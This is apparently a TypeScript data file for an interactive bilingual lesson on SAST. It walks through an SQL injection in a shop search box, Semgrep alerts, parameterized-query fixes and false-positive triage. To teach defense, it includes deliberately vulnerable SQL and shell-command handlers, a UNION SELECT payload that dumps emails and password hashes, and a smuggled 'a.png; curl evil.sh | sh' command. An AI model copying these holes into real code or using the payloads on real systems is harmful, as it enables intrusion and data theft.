import type { LogLine } from '../../data/stacks'
import type { Localized } from '../../i18n/strings'
import type { Stack } from '../../lib/prefs'
import type { ChapterStep, Objective } from '../types'

export const STEP = { inject: 0, scan: 1, fix: 2, noise: 3, challenge: 4 } as const

export const steps: ChapterStep[] = [
  {
    short: { fr: 'Injection', en: 'Injection' },
    title: { fr: 'Injecter du SQL dans une recherche', en: 'Injecting SQL into a search' },
    text: {
      fr: 'La boutique a un champ de recherche. Le code colle le texte tapé directement dans la requête SQL. Essayez une recherche normale, puis la version piégée : la base exécute ce que l’attaquant a écrit. Les tests passent quand même, car aucun ne tape de guillemet.',
      en: 'The shop has a search box. The code pastes the typed text straight into the SQL query. Try a normal search, then the rigged one: the database runs what the attacker wrote. The tests still pass, because none of them types a quote.',
    },
    keyIdea: {
      fr: 'Une donnée venue de l’utilisateur ne doit jamais devenir du SQL. En 2023, une injection SQL dans MOVEit Transfer a permis au groupe CL0P de voler les données de nombreuses organisations.',
      en: 'Data coming from a user must never become SQL. In 2023, an SQL injection in MOVEit Transfer let the CL0P group steal data from many organizations.',
    },
    kind: 'practice',
    source: {
      label: {
        fr: 'CISA, avis AA23-158A : MOVEit Transfer (CVE-2023-34362)',
        en: 'CISA, advisory AA23-158A: MOVEit Transfer (CVE-2023-34362)',
      },
      url: 'https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a',
    },
  },
  {
    short: { fr: 'Le scanner', en: 'The scanner' },
    title: { fr: 'Le SAST lit le code sans l’exécuter', en: 'SAST reads the code without running it' },
    text: {
      fr: 'On ajoute une station SAST au pipeline. Le scanner (ici Semgrep) suit la donnée : elle entre par la requête HTTP, la source, et finit dans la requête SQL, le puits. Il signale la règle et la ligne, et la rame s’arrête au portique.',
      en: 'A SAST station joins the pipeline. The scanner (Semgrep here) follows the data: it comes in through the HTTP request, the source, and ends up in the SQL query, the sink. It reports the rule and the line, and the train stops at the gate.',
    },
    keyIdea: {
      fr: 'Le SAST cherche des motifs dangereux dans le code source, avant même que l’application tourne.',
      en: 'SAST looks for dangerous patterns in the source code, before the app even runs.',
    },
    kind: 'concept',
  },
  {
    short: { fr: 'Corriger', en: 'Fix' },
    title: { fr: 'Corriger avec une requête paramétrée', en: 'Fixing it with a parameterized query' },
    text: {
      fr: 'Passez la ligne en requête paramétrée : le texte de l’utilisateur est envoyé à part, comme une valeur. Rejouez l’attaque, puis regardez le scanner et la rame.',
      en: 'Switch the line to a parameterized query: the user’s text is sent separately, as a value. Replay the attack, then watch the scanner and the train.',
    },
    keyIdea: {
      fr: 'Avec une requête paramétrée, la base reçoit le SQL et les valeurs séparément. La recherche piégée devient un texte qu’aucun produit ne contient.',
      en: 'With a parameterized query, the database gets the SQL and the values separately. The rigged search becomes a text no product contains.',
    },
    kind: 'practice',
  },
  {
    short: { fr: 'Faux positif', en: 'False positive' },
    title: { fr: 'Quand le scanner se trompe', en: 'When the scanner is wrong' },
    text: {
      fr: 'Un collègue ajoute le tri par prix. Le scanner signale la nouvelle ligne, alors que la colonne de tri vient d’une liste fixée dans le code. Choisissez quoi faire de cette alerte.',
      en: 'A colleague adds sorting by price. The scanner flags the new line, although the sort column comes from a list fixed in the code. Decide what to do with this alert.',
    },
    keyIdea: {
      fr: 'Un faux positif se traite ligne par ligne, avec la raison écrite à côté. Désactiver la règle entière rend le scanner aveugle pour tout le dépôt.',
      en: 'A false positive is handled line by line, with the reason written next to it. Turning off the whole rule makes the scanner blind for the entire repository.',
    },
    kind: 'practice',
  },
  {
    short: { fr: 'Défi', en: 'Challenge' },
    title: { fr: 'Défi : trier les alertes', en: 'Challenge: triage the alerts' },
    text: {
      fr: 'Le scanner signale trois lignes dans le nouveau code des commandes. Pour chacune, décidez : à corriger, ou faux positif. La rame repart quand les trois décisions sont justes.',
      en: 'The scanner flags three lines in the new orders code. For each one, decide: fix it, or false positive. The train sets off again once all three calls are right.',
    },
    keyIdea: {
      fr: 'Pour juger une alerte, remontez d’où vient la donnée : de l’utilisateur, ou d’une valeur écrite dans le code.',
      en: 'To judge an alert, trace where the data comes from: from the user, or from a value written in the code.',
    },
    kind: 'challenge',
  },
]

export const objectives: Objective[] = [
  { text: { fr: 'Voir comment une injection SQL détourne une requête', en: 'See how an SQL injection hijacks a query' }, step: STEP.inject },
  { text: { fr: 'Lire une alerte SAST : règle, source, puits, ligne', en: 'Read a SAST alert: rule, source, sink, line' }, step: STEP.scan },
  { text: { fr: 'Corriger avec une requête paramétrée', en: 'Fix it with a parameterized query' }, step: STEP.fix },
  { text: { fr: 'Traiter un faux positif sans aveugler le scanner', en: 'Handle a false positive without blinding the scanner' }, step: STEP.noise },
]

/** The search handler of chapters 2.1 and 2.4, per stack. */
export interface SearchCode {
  file: string
  lines: string[]
  /** Line indexes of the user input (source) and the SQL call (sink). */
  source: number
  sink: number
  /** The sink once parameterized. */
  fixedSink: string
}

export const searchCode: Record<Stack, SearchCode> = {
  node: {
    file: 'src/search.ts',
    lines: [
      "import { db } from './db'",
      '',
      'export async function search(req: Request, res: Response) {',
      '  const q = String(req.query.q)',
      "  const rows = await db.query(`SELECT name, price FROM products WHERE name LIKE '%${q}%'`)",
      '  res.json(rows)',
      '}',
    ],
    source: 3,
    sink: 4,
    fixedSink: "  const rows = await db.query('SELECT name, price FROM products WHERE name LIKE $1', [`%${q}%`])",
  },
  python: {
    file: 'app/search.py',
    lines: [
      'from app.db import cursor',
      '',
      '@app.get("/search")',
      'def search():',
      '    q = request.args.get("q", "")',
      '    cursor.execute(f"SELECT name, price FROM products WHERE name LIKE \'%{q}%\'")',
      '    return jsonify(cursor.fetchall())',
    ],
    source: 4,
    sink: 5,
    fixedSink: '    cursor.execute("SELECT name, price FROM products WHERE name LIKE %s", (f"%{q}%",))',
  },
  go: {
    file: 'search.go',
    lines: [
      'func search(w http.ResponseWriter, r *http.Request) {',
      '\tq := r.URL.Query().Get("q")',
      '\trows, err := db.Query("SELECT name, price FROM products WHERE name LIKE \'%" + q + "%\'")',
      '\tif err != nil {',
      '\t\thttp.Error(w, "search failed", 500)',
      '\t\treturn',
      '\t}',
      '\twriteJSON(w, rows)',
      '}',
    ],
    source: 1,
    sink: 2,
    fixedSink: '\trows, err := db.Query("SELECT name, price FROM products WHERE name LIKE $1", "%"+q+"%")',
  },
}

/** Placeholder of a query parameter, per database driver. */
export const placeholder: Record<Stack, string> = { node: '$1', python: '%s', go: '$1' }

export type Payload = 'normal' | 'attack'
export const PAYLOADS: Payload[] = ['normal', 'attack']
export const payloadValue: Record<Payload, string> = {
  normal: 'lamp',
  attack: "' UNION SELECT email, password_hash FROM users --",
}

/** What the database sends back for each search, with the query built by hand. */
export const results: Record<Payload, [string, string][]> = {
  normal: [
    ['Desk lamp', '39.00'],
    ['Lamp shade', '12.50'],
  ],
  attack: [
    ['alice@example.com', '$2b$12$Kq1v…xW8e'],
    ['bob@example.com', '$2b$12$9fTz…Lp0a'],
    ['admin@shop.example', '$2b$12$Hd3m…Qe7c'],
  ],
}

export const queryOf = (payload: Payload) =>
  `SELECT name, price FROM products WHERE name LIKE '%${payloadValue[payload]}%'`

/** The search handler once sorting is added: the sort column comes from an allowlist. */
export interface NoiseCode {
  lines: string[]
  /** The line the scanner flags. */
  flagged: number
  /** The suppression comment, written on the line above the finding. */
  suppress: string
}

export const noiseCode: Record<Stack, NoiseCode> = {
  node: {
    lines: [
      "const SORTS = new Map([['price', 'price'], ['name', 'name']])",
      '',
      'export async function search(req: Request, res: Response) {',
      '  const q = String(req.query.q)',
      "  const sort = SORTS.get(String(req.query.sort)) ?? 'name'",
      "  const rows = await db.query('SELECT name, price FROM products WHERE name LIKE $1 ORDER BY ' + sort, [`%${q}%`])",
      '  res.json(rows)',
      '}',
    ],
    flagged: 5,
    suppress: '  // nosemgrep: tainted-sql-string -- sort only comes from the SORTS allowlist',
  },
  python: {
    lines: [
      'SORTS = {"price": "price", "name": "name"}',
      '',
      '@app.get("/search")',
      'def search():',
      '    q = request.args.get("q", "")',
      '    sort = SORTS.get(request.args.get("sort"), "name")',
      '    cursor.execute("SELECT name, price FROM products WHERE name LIKE %s ORDER BY " + sort, (f"%{q}%",))',
      '    return jsonify(cursor.fetchall())',
    ],
    flagged: 6,
    suppress: '    # nosemgrep: tainted-sql-string -- sort only comes from the SORTS allowlist',
  },
  go: {
    lines: [
      'var sorts = map[string]string{"price": "price", "name": "name"}',
      '',
      'func search(w http.ResponseWriter, r *http.Request) {',
      '\tq := r.URL.Query().Get("q")',
      '\tsort, ok := sorts[r.URL.Query().Get("sort")]',
      '\tif !ok {',
      '\t\tsort = "name"',
      '\t}',
      '\trows, err := db.Query("SELECT name, price FROM products WHERE name LIKE $1 ORDER BY "+sort, "%"+q+"%")',
      '\twriteJSON(w, rows, err)',
      '}',
    ],
    flagged: 8,
    suppress: '\t// nosemgrep: tainted-sql-string -- sort only comes from the sorts allowlist',
  },
}

export type Triage = 'fp' | 'disable' | 'param'
export const TRIAGES: Triage[] = ['param', 'fp', 'disable']

export const triageLabel: Record<Triage, Localized> = {
  param: { fr: 'Paramétrer aussi le tri', en: 'Parameterize the sort too' },
  fp: { fr: 'Marquer faux positif, avec la raison', en: 'Mark as false positive, with the reason' },
  disable: { fr: 'Désactiver la règle partout', en: 'Turn the rule off everywhere' },
}

export const triageOutcome: Record<Triage, Localized> = {
  param: {
    fr: 'Impossible ici : une base n’accepte des paramètres que pour des valeurs, pas pour un nom de colonne. Pour ORDER BY, la liste fixe est justement la bonne protection.',
    en: 'Not possible here: a database only accepts parameters for values, not for a column name. For ORDER BY, the fixed list is the right protection.',
  },
  fp: {
    fr: 'Bon choix. Le commentaire nosemgrep ne vaut que pour cette ligne, et la raison reste lisible en revue. La règle continue de surveiller tout le reste.',
    en: 'Good call. The nosemgrep comment only covers this line, and the reason stays readable in review. The rule keeps watching everything else.',
  },
  disable: {
    fr: 'La rame passe, mais le scanner ne surveille plus aucune requête SQL du dépôt. La prochaine vraie injection arrivera en prod sans alerte.',
    en: 'The train gets through, but the scanner no longer watches any SQL query in the repository. The next real injection will reach production without an alert.',
  },
}

/** End challenge: a new orders handler with three findings to triage. */
export interface Finding {
  rule: string
  message: string
  real: boolean
  right: Localized
  wrong: Localized
}

export const findings: Finding[] = [
  {
    rule: 'tainted-sql-string',
    message: 'User input reaches a SQL query built by hand.',
    real: true,
    right: {
      fr: 'Oui : l’identifiant vient de l’URL, l’attaquant le choisit. Une requête paramétrée règle le problème.',
      en: 'Yes: the id comes from the URL, so the attacker picks it. A parameterized query fixes it.',
    },
    wrong: {
      fr: 'L’identifiant vient de l’URL, donc de l’utilisateur : c’est une vraie injection.',
      en: 'The id comes from the URL, so from the user: this is a real injection.',
    },
  },
  {
    rule: 'sql-string-concat',
    message: 'SQL query built with string concatenation.',
    real: false,
    right: {
      fr: 'Oui : le nom de table est une constante écrite dans le code, aucun utilisateur ne peut la changer. Un nosemgrep avec la raison suffit.',
      en: 'Yes: the table name is a constant written in the code, no user can change it. A nosemgrep with the reason is enough.',
    },
    wrong: {
      fr: 'Il n’y a rien à corriger : la valeur collée est une constante du code, pas une donnée de l’utilisateur.',
      en: 'There is nothing to fix: the pasted value is a constant from the code, not user data.',
    },
  },
  {
    rule: 'shell-command-injection',
    message: 'User input reaches a shell command.',
    real: true,
    right: {
      fr: 'Oui : le nom de fichier vient de la requête. Avec « a.png; curl evil.sh | sh », le shell exécuterait la suite. On passe les arguments sans shell.',
      en: 'Yes: the file name comes from the request. With "a.png; curl evil.sh | sh", the shell would run the rest. Pass the arguments without a shell.',
    },
    wrong: {
      fr: 'Le nom de fichier vient de l’utilisateur, et le shell interprète les ; et les |. C’est une injection de commande.',
      en: 'The file name comes from the user, and the shell interprets ; and |. This is a command injection.',
    },
  },
]

export interface ChallengeCode {
  file: string
  lines: string[]
  /** Line index of each finding, in the order of `findings`. */
  at: number[]
}

export const challengeCode: Record<Stack, ChallengeCode> = {
  node: {
    file: 'src/orders.ts',
    lines: [
      "import { execSync } from 'node:child_process'",
      '',
      "const TABLE = 'orders'",
      '',
      'export async function order(req: Request, res: Response) {',
      "  const rows = await db.query('SELECT * FROM orders WHERE id = ' + req.params.id)",
      "  const total = await db.query('SELECT COUNT(*) FROM ' + TABLE)",
      "  execSync('convert ' + req.query.file + ' invoice.pdf')",
      '  res.json({ order: rows[0], total })',
      '}',
    ],
    at: [5, 6, 7],
  },
  python: {
    file: 'app/orders.py',
    lines: [
      'import subprocess',
      '',
      'TABLE = "orders"',
      '',
      '@app.get("/orders/<order_id>")',
      'def order(order_id):',
      '    cursor.execute("SELECT * FROM orders WHERE id = " + order_id)',
      '    row = cursor.fetchone()',
      '    cursor.execute("SELECT COUNT(*) FROM " + TABLE)',
      '    subprocess.run("convert " + request.args["file"] + " invoice.pdf", shell=True)',
      '    return jsonify(row)',
    ],
    at: [6, 8, 9],
  },
  go: {
    file: 'orders.go',
    lines: [
      'const table = "orders"',
      '',
      'func order(w http.ResponseWriter, r *http.Request) {',
      '\trow := db.QueryRow("SELECT * FROM orders WHERE id = " + r.PathValue("id"))',
      '\ttotal := db.QueryRow("SELECT COUNT(*) FROM " + table)',
      '\tfile := r.URL.Query().Get("file")',
      '\texec.Command("sh", "-c", "convert "+file+" invoice.pdf").Run()',
      '\twriteJSON(w, row, total)',
      '}',
    ],
    at: [3, 4, 6],
  },
}

/** Semgrep-style output for a list of findings on a file. */
export function semgrepOutput(file: string, items: { rule: string; message: string; line: number; code: string }[]): LogLine[] {
  const out: LogLine[] = [{ text: '$ semgrep scan --config p/default --error', tone: 'cmd' }]
  if (items.length === 0) {
    out.push({ text: 'Ran 1,062 rules on 14 files: 0 findings.', tone: 'ok' })
    return out
  }
  out.push({ text: `  ${file}`, tone: 'muted' })
  for (const f of items) {
    out.push(
      { text: `   ❯❯❱ ${f.rule}`, tone: 'fail' },
      { text: `       ${f.message}`, tone: 'muted' },
      { text: `       ${f.line}┆ ${f.code.trim()}`, tone: 'warn' },
    )
  }
  out.push({ text: `Ran 1,062 rules on 14 files: ${items.length} finding${items.length > 1 ? 's' : ''}.`, tone: 'fail' })
  return out
}

export const SQLI = { rule: 'tainted-sql-string', message: 'User input reaches a SQL query built by hand. Use a parameterized query.' }

export const text = {
  commit: { fr: 'Commit', en: 'Commit' },
  sast: { fr: 'SAST', en: 'SAST' },
  tests: { fr: 'Tests', en: 'Tests' },
  prod: { fr: 'Prod', en: 'Prod' },
  code: { fr: 'Code', en: 'Code' },
  shop: { fr: 'La boutique', en: 'The shop' },
  scanner: { fr: 'Scanner', en: 'Scanner' },
  views: { fr: 'Vue', en: 'View' },
  search: { fr: 'Recherche', en: 'Search' },
  normal: { fr: 'Recherche normale', en: 'Normal search' },
  attack: { fr: 'Recherche piégée', en: 'Rigged search' },
  sentQuery: { fr: 'Requête envoyée à la base', en: 'Query sent to the database' },
  params: { fr: 'valeur envoyée à part', en: 'value sent separately' },
  answer: { fr: 'Réponse de la base', en: 'Database answer' },
  noRows: { fr: 'aucun produit trouvé', en: 'no product found' },
  leakedUsers: {
    fr: 'La base renvoie les e-mails et les empreintes de mots de passe des clients.',
    en: 'The database returns the customers’ e-mails and password hashes.',
  },
  testsGreen: {
    fr: 'Tests verts : aucun test ne tape de guillemet dans la recherche.',
    en: 'Tests green: no test types a quote into the search.',
  },
  byHand: { fr: 'Concaténation', en: 'Concatenation' },
  parameterized: { fr: 'Requête paramétrée', en: 'Parameterized query' },
  lineMode: { fr: 'Écriture de la requête', en: 'How the query is written' },
  source: { fr: 'source', en: 'source' },
  sink: { fr: 'puits', en: 'sink' },
  sourceSink: {
    fr: 'Source : la donnée entre par la requête HTTP. Puits : elle finit dans la requête SQL. Entre les deux, rien ne la contrôle.',
    en: 'Source: the data comes in through the HTTP request. Sink: it ends up in the SQL query. In between, nothing checks it.',
  },
  blocked: { fr: 'bloqué', en: 'blocked' },
  passed: { fr: 'passé', en: 'passed' },
  blind: { fr: 'passé, règle coupée', en: 'passed, rule off' },
  pickTriage: { fr: 'Que faites-vous de cette alerte ?', en: 'What do you do with this alert?' },
  fix: { fr: 'À corriger', en: 'Fix it' },
  fp: { fr: 'Faux positif', en: 'False positive' },
  decided: { fr: 'triées', en: 'triaged' },
  triageHint: {
    fr: 'Pour chaque alerte, regardez d’où vient la valeur collée dans la requête ou la commande.',
    en: 'For each alert, look at where the value pasted into the query or command comes from.',
  },
  solved: {
    fr: 'Deux vraies failles corrigées, un faux positif annoté. Le portique laisse passer la rame.',
    en: 'Two real flaws fixed, one false positive annotated. The gate lets the train through.',
  },
  inspectHint: {
    fr: 'Ce que le SAST voit, ce qu’il ne voit pas, et comment l’ajouter au pipeline.',
    en: 'What SAST sees, what it misses, and how to add it to the pipeline.',
  },
  sees: { fr: 'Ce que le SAST voit bien', en: 'What SAST sees well' },
  seesList: {
    fr: 'Injections SQL et de commandes|Fonctions dangereuses (eval, désérialisation)|Secrets et algorithmes faibles écrits dans le code',
    en: 'SQL and command injections|Dangerous functions (eval, deserialization)|Secrets and weak algorithms written in the code',
  },
  misses: { fr: 'Ce qu’il ne voit pas', en: 'What it misses' },
  missesList: {
    fr: 'La configuration du serveur en prod (c’est le rôle du DAST, chapitre 2.8)|Les failles dans les dépendances (chapitre 2.5)|Les erreurs de logique : un client qui voit la commande d’un autre',
    en: 'The production server configuration (that is DAST, chapter 2.8)|Flaws inside dependencies (chapter 2.5)|Logic errors: a customer seeing someone else’s order',
  },
  tools: { fr: 'Outils', en: 'Tools' },
  toolsText: {
    fr: 'Semgrep (version communautaire, libre) couvre les trois langages. CodeQL aussi, gratuit pour les dépôts publics. Bandit est spécialisé Python, gosec spécialisé Go.',
    en: 'Semgrep (community edition, open source) covers all three languages. So does CodeQL, free for public repositories. Bandit is specialized for Python, gosec for Go.',
  },
  inThePipeline: { fr: 'Dans le pipeline', en: 'In the pipeline' },
  gitlabNote: {
    fr: 'Le modèle GitLab produit un rapport sans faire échouer le pipeline : le blocage se règle ensuite par une politique.',
    en: 'The GitLab template produces a report without failing the pipeline: blocking is set up afterwards with a policy.',
  },
} satisfies Record<string, Localized>
